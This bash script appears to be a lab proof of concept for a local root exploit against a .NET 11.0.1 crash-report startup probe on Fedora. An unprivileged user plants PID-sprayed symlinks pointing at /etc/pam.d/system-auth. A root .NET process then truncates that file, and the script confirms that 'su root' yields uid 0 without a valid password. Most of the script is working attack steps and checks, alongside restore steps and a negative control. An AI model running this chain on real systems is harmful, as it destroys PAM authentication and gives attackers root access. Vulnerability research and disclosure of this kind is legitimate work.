#!/usr/bin/env bash
# E21 Q26: stock Fedora PAM downstream chain from the .NET 11 in-proc crash-report startup probe.
# Inert local lab inside a disposable Fedora container on an Aeora public GitHub-hosted runner.
# No external target, credential, customer data or production system is used.
set -euxo pipefail

OUT=/lab/out/fedora
mkdir -p "$OUT"
exec > >(tee "$OUT/run.log") 2>&1

echo "== host =="
uname -a
cat /etc/fedora-release 2>/dev/null || cat /etc/os-release
id
getenforce 2>/dev/null || true

echo "== install runtime dependencies and official .NET 11.0.1 runtime =="
dnf -y --setopt=install_weak_deps=False install curl tar gzip python3 libicu openssl-libs krb5-libs zlib ca-certificates passwd util-linux >/dev/null
curl -sSL https://dot.net/v1/dotnet-install.sh -o /tmp/dotnet-install.sh
bash /tmp/dotnet-install.sh --channel 11.0 --version 11.0.1 --runtime dotnet --architecture x64 --install-dir /opt/dotnet --no-path | tee "$OUT/install.log"
/opt/dotnet/dotnet --info | tee "$OUT/dotnet-info.txt"
RUNTIME=/opt/dotnet/shared/Microsoft.NETCore.App/11.0.1
sha256sum "$RUNTIME/libcoreclr.so" | tee "$OUT/libcoreclr.sha256"
sha256sum /lab/app/CrashProbe.dll /lab/app/CrashProbe.runtimeconfig.json | tee "$OUT/app.sha256"

echo "== kernel gates =="
for f in /proc/sys/fs/protected_symlinks /proc/sys/fs/protected_regular /proc/sys/fs/protected_hardlinks /proc/sys/kernel/ns_last_pid /proc/sys/kernel/pid_max; do
  printf '%s=' "$f"
  cat "$f"
done | tee "$OUT/kernel-gates.txt"

echo "== stock PAM configuration =="
if [ ! -e /etc/pam.d/system-auth ]; then
  echo "E21_Q26_FEDORA_PRECONDITION=MISSING_SYSTEM_AUTH"
  ls -la /etc/pam.d
  exit 2
fi
grep -n -E '^(auth|account|password|session)' /etc/pam.d/su | tee "$OUT/pam-su-lines.txt"
grep -n -E 'substack|include' /etc/pam.d/su | tee "$OUT/pam-su-includes.txt"
for f in /etc/pam.d/login /etc/pam.d/sshd /etc/pam.d/postlogin; do
  if [ -f "$f" ]; then
    echo "=== $f ==="
    cat "$f"
  fi
done | tee "$OUT/pam-related.txt"
readlink -f /etc/pam.d/system-auth | tee "$OUT/system-auth-realpath.txt"
stat -Lc '%n inode=%i size=%s mode=%a owner=%u:%g' /etc/pam.d/system-auth | tee "$OUT/system-auth-stock-stat.txt"
stat -c '%n mode=%a owner=%u:%g' "$(readlink -f /etc/pam.d/system-auth)" | tee "$OUT/system-auth-target-stat.txt"
sha256sum /etc/pam.d/system-auth | tee "$OUT/system-auth-stock.sha256"
cp -a /etc/pam.d/su "$OUT/su.pam.stock"
cp -a "$(readlink -f /etc/pam.d/system-auth)" "$OUT/system-auth.target.stock"

if ! grep -qiE '^auth[[:space:]]+substack[[:space:]]+system-auth' /etc/pam.d/su; then
  echo "E21_Q26_FEDORA_PRECONDITION=NOT_STOCK_SUBSTACK"
  exit 2
fi
echo "E21_Q26_FEDORA_PRECONDITION=stock su auth substack system-auth"

useradd -m -u 1001 -s /bin/bash e21attacker
id e21attacker
# Ensure the baseline su path really requires a password. The value is ephemeral and synthetic.
set +x
pw="E21-synthetic-$(cat /proc/sys/kernel/random/uuid)"
echo "root:$pw" | chpasswd
unset pw
set -x

fail=0
pass() { echo "PASS $*"; }
fails() { echo "FAIL $*"; fail=1; }

make_sentinel() {
  local f="$1"
  dd if=/dev/zero of="$f" bs=1 count=40 status=none
  chmod 600 "$f"
  chown root:root "$f"
}

count_probe_links() {
  find "$1" -maxdepth 1 -name '.probe-*' -type l 2>/dev/null | wc -l | tr -d ' '
}

echo "== baseline: stock su root must reject a wrong password =="
python3 /lab/su_probe.py E21-synthetic-wrong > "$OUT/baseline-su.txt" 2>&1 || true
cat "$OUT/baseline-su.txt"
if grep -q '^SU_UID0=NO$' "$OUT/baseline-su.txt"; then pass "baseline su root rejected without valid credentials"; else fails "baseline su root unexpectedly succeeded"; fi
if grep -q '^SU_PROMPTED=YES$' "$OUT/baseline-su.txt"; then pass "baseline su prompted for a password"; else echo "WARN baseline su did not prompt"; fi

echo "== attacker cannot truncate the PAM file directly =="
set +e
runuser -u e21attacker -- bash -c ': > /etc/pam.d/system-auth' > "$OUT/direct-truncate.txt" 2>&1
direct_rc=$?
set -e
echo "direct_truncate_rc=$direct_rc" | tee "$OUT/direct-truncate.rc"
if [ "$direct_rc" -ne 0 ]; then pass "direct attacker truncate of system-auth denied"; else fails "direct attacker truncate unexpectedly succeeded"; fi
sha256sum /etc/pam.d/system-auth

echo "== attacker-owned crash report root and PID-sprayed probe symlinks =="
rm -rf /tmp/e21crash
install -d -o e21attacker -g e21attacker -m 0755 /tmp/e21crash
runuser -u e21attacker -- mkdir -p /tmp/e21crash/.dotnet/crash-reports
runuser -u e21attacker -- bash -c 'stat -c "%n %a %U:%G" /tmp/e21crash /tmp/e21crash/.dotnet /tmp/e21crash/.dotnet/crash-reports' | tee "$OUT/tree-owner.txt"
fallback_start="$(cat /proc/sys/kernel/ns_last_pid)"
runuser -u e21attacker -- python3 /lab/plant_probes.py /etc/pam.d/system-auth /tmp/e21crash/.dotnet/crash-reports 20000 "$fallback_start" | tee "$OUT/plant.txt"
links_before="$(count_probe_links /tmp/e21crash/.dotnet/crash-reports)"
echo "probe_links_before=$links_before" | tee "$OUT/links-before.txt"

echo "== root victim: .NET 11.0.1 startup probe follows the pre-planted symlink =="
make_sentinel /root/e21-victim-sentinel
DOTNET_EnableCrashReport=1 \
DOTNET_DbgEnableMiniDump=0 \
DOTNET_CrashReportRootPath=/tmp/e21crash \
/opt/dotnet/dotnet /lab/app/CrashProbe.dll > "$OUT/victim.log" 2>&1 &
child=$!
for i in $(seq 1 100); do
  if grep -q 'CrashProbe pid=' "$OUT/victim.log" 2>/dev/null; then break; fi
  sleep 0.05
done
vpid="$(sed -n 's/^CrashProbe pid=\([0-9][0-9]*\)$/\1/p' "$OUT/victim.log" | head -1)"
if [ -n "$vpid" ] && [ -r "/proc/$vpid/status" ]; then
  grep '^Uid:' "/proc/$vpid/status" | tee "$OUT/victim.proc-uid.txt" || true
  grep '^Uid:[[:space:]]*0[[:space:]]' "/proc/$vpid/status" >/dev/null && pass "root victim process runs as UID 0" || fails "victim process is not UID 0"
fi
wait "$child" || true
echo "VICTIM_PID=${vpid:-unknown}"
links_after="$(count_probe_links /tmp/e21crash/.dotnet/crash-reports)"
echo "probe_links_after=$links_after" | tee "$OUT/links-after.txt"
stat -Lc 'inode=%i size=%s mode=%a owner=%u:%g' /etc/pam.d/system-auth | tee "$OUT/system-auth-after-stat.txt"
stat -Lc 'inode=%i size=%s mode=%a owner=%u:%g' /root/e21-victim-sentinel | tee "$OUT/victim-sentinel-after.txt"
system_auth_size="$(stat -Lc %s /etc/pam.d/system-auth)"
system_auth_ino_before="$(sed -n 's/.*inode=\([0-9][0-9]*\).*/\1/p' "$OUT/system-auth-stock-stat.txt")"
system_auth_ino_after="$(stat -Lc %i /etc/pam.d/system-auth)"
if [ "$system_auth_size" = "0" ] && [ "$system_auth_ino_before" = "$system_auth_ino_after" ]; then pass "root victim truncated system-auth to zero in place"; else fails "system-auth was not truncated in place"; fi
if [ "$links_after" = "$((links_before - 1))" ]; then pass "exactly one planted probe symlink consumed"; else fails "probe symlink count delta unexpected ($links_before -> $links_after)"; fi
if [ -n "$vpid" ] && [ ! -e "/tmp/e21crash/.dotnet/crash-reports/.probe-$vpid" ] && [ ! -L "/tmp/e21crash/.dotnet/crash-reports/.probe-$vpid" ]; then pass "victim probe symlink consumed"; else fails "victim probe symlink still present"; fi

echo "== downstream: stock su root after system-auth was emptied =="
python3 /lab/su_probe.py E21-synthetic-wrong > "$OUT/after-su.txt" 2>&1 || true
cat "$OUT/after-su.txt"
if grep -q '^SU_UID0=YES$' "$OUT/after-su.txt"; then pass "su root returned uid 0 without valid credentials"; else fails "su root still required a password"; fi

echo "== restore PAM and run negative control with EnableCrashReport=0 =="
real_auth="$(readlink -f /etc/pam.d/system-auth)"
cp -a "$OUT/system-auth.target.stock" "$real_auth"
stock_sha="$(sha256sum /etc/pam.d/system-auth | awk '{print $1}')"
restored_sha="$(awk '{print $1}' "$OUT/system-auth-stock.sha256")"
if [ "$stock_sha" = "$restored_sha" ]; then pass "stock system-auth restored"; else fails "system-auth restore hash mismatch"; fi
python3 /lab/su_probe.py E21-synthetic-wrong > "$OUT/restored-su.txt" 2>&1 || true
if grep -q '^SU_UID0=NO$' "$OUT/restored-su.txt"; then pass "restored stock su root rejects wrong password"; else fails "restored stock su root unexpectedly succeeded"; fi

rm -rf /tmp/e21crash-ctl
install -d -o e21attacker -g e21attacker -m 0755 /tmp/e21crash-ctl
runuser -u e21attacker -- mkdir -p /tmp/e21crash-ctl/.dotnet/crash-reports
fallback_ctl="$(cat /proc/sys/kernel/ns_last_pid)"
runuser -u e21attacker -- python3 /lab/plant_probes.py /etc/pam.d/system-auth /tmp/e21crash-ctl/.dotnet/crash-reports 20000 "$fallback_ctl" | tee "$OUT/control-plant.txt"
ctl_links_before="$(count_probe_links /tmp/e21crash-ctl/.dotnet/crash-reports)"
DOTNET_EnableCrashReport=0 \
DOTNET_DbgEnableMiniDump=0 \
DOTNET_CrashReportRootPath=/tmp/e21crash-ctl \
/opt/dotnet/dotnet /lab/app/CrashProbe.dll > "$OUT/control-victim.log" 2>&1 || true
ctl_vpid="$(sed -n 's/^CrashProbe pid=\([0-9][0-9]*\)$/\1/p' "$OUT/control-victim.log" | head -1)"
ctl_links_after="$(count_probe_links /tmp/e21crash-ctl/.dotnet/crash-reports)"
ctl_sha="$(sha256sum /etc/pam.d/system-auth | awk '{print $1}')"
if [ "$ctl_sha" = "$restored_sha" ]; then pass "gate-off control leaves system-auth unchanged"; else fails "gate-off control changed system-auth"; fi
if [ -n "$ctl_vpid" ] && [ -L "/tmp/e21crash-ctl/.dotnet/crash-reports/.probe-$ctl_vpid" ]; then pass "gate-off control leaves victim probe symlink planted"; else fails "gate-off control unexpectedly consumed probe symlink"; fi
python3 /lab/su_probe.py E21-synthetic-wrong > "$OUT/control-su.txt" 2>&1 || true
if grep -q '^SU_UID0=NO$' "$OUT/control-su.txt"; then pass "gate-off control still rejects su root"; else fails "gate-off control unexpectedly allowed su root"; fi

echo "== Summary =="
echo "E21_Q26_FEDORA_IMAGE=fedora:45"
echo "E21_Q26_FEDORA_RUNTIME=Microsoft.NETCore.App 11.0.1"
echo "E21_Q26_FEDORA_PAM=stock auth substack system-auth"
echo "E21_Q26_FEDORA_RESULT=$([ "$fail" = 0 ] && echo PASS || echo FAIL)"
exit "$fail"
